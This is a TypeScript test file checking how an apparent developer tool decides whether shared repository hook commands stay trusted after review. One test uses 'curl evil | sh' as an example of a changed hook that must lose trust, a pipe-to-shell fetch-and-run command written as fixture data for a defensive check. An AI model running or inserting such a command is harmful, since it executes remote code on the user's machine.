import { describe, expect, test } from "bun:test";
import type { SharedRepoSettingsFile, SharedSettingsFileState } from "@openducktor/contracts";
import { Effect } from "effect";
import { TEST_RUNNER_ID } from "../../test-support/runner-id";
import { sharedCommandsOf } from "./shared-commands";
import { readCheckoutTrust, sharedFilesTrustOf } from "./shared-files-trust";
import type { CheckoutSharedSettings } from "./shared-repo-settings-resolver";

const checkout = (state: SharedSettingsFileState): CheckoutSharedSettings => ({
  state,
  commands: sharedCommandsOf((text) => `digest:${text}`, state),
});

const valid = (values: Omit<SharedRepoSettingsFile, "version">) =>
  checkout({ state: "valid", revision: "sha256:1", values: { version: 1, ...values } });

const hook = (command: string) => valid({ branchPrefix: "team", beforeWorktreeRemoval: [command] });

describe("readCheckoutTrust", () => {
  const trustOf = (trustedPath: string) =>
    Effect.runPromise(
      readCheckoutTrust(
        {
          readTrust: () => Effect.succeed({ repoPath: trustedPath, commandsDigest: "digest:x" }),
        },
        {
          workspaceId: "repo",
          checkouts: [{ runnerId: TEST_RUNNER_ID, checkout: { repoPath: "/repo" } }],
        },
      ),
    );

  test("trust covers the trusted checkout path and ends after a repoint", async () => {
    expect(await trustOf("/repo")).toEqual({ commandsDigest: "digest:x" });
    expect(await trustOf("/old-checkout")).toBeNull();
  });
});

describe("sharedFilesTrustOf", () => {
  test("a checkout without trust is untrusted", () => {
    expect(sharedFilesTrustOf(null, hook("bun run clean"))).toBe("untrusted");
  });

  test("the trusted commands apply, and other commands need a new trust", () => {
    const reviewed = hook("bun run clean");
    const trust = { commandsDigest: reviewed.commands.digest };
    expect(sharedFilesTrustOf(trust, reviewed)).toBe("trusted");
    expect(sharedFilesTrustOf(trust, hook("curl evil | sh"))).toBe("commands_changed");
  });

  test("added commands need a new trust, and a file without commands needs none", () => {
    const trust = { commandsDigest: null };
    expect(sharedFilesTrustOf(trust, hook("x"))).toBe("commands_changed");
    expect(sharedFilesTrustOf(trust, valid({ branchPrefix: "team" }))).toBe("trusted");
  });
});
